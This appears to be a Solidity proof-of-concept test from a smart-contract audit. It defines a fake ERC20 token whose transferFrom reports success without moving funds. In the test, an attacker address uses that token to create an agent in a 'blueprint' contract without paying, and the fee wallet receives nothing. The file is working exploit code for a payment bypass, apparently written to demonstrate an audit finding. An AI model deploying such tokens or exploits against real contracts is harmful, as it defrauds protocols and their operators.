// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// Closest realistic variant: a non-compliant token whose transferFrom returns
// true without moving any funds. SafeERC20's return-value check passes, so the
// payment gate is bypassed and the fee wallet receives nothing.
contract LyingToken_9015_L06_r2 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        LyingToken_9015_L06_r2 token = new LyingToken_9015_L06_r2();
        address tokenAddr = address(token);
        uint256 largeCost = 1e30;

        // Owner configures the lying token with a very large create-agent cost
        blueprint.addPaymentAddress(tokenAddr);
        blueprint.setCreateAgentTokenCost(tokenAddr, largeCost);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(tokenAddr);
        _impact("token_decimals", 18);
        _impact("cond_noncompliant_token", 1);

        bytes32 projectId = keccak256("max-cost-bypass");
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url",
            tokenAddr
        );

        assertTrue(requestID != bytes32(0), "agent creation should succeed without payment");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet should not receive tokens");
    }
}
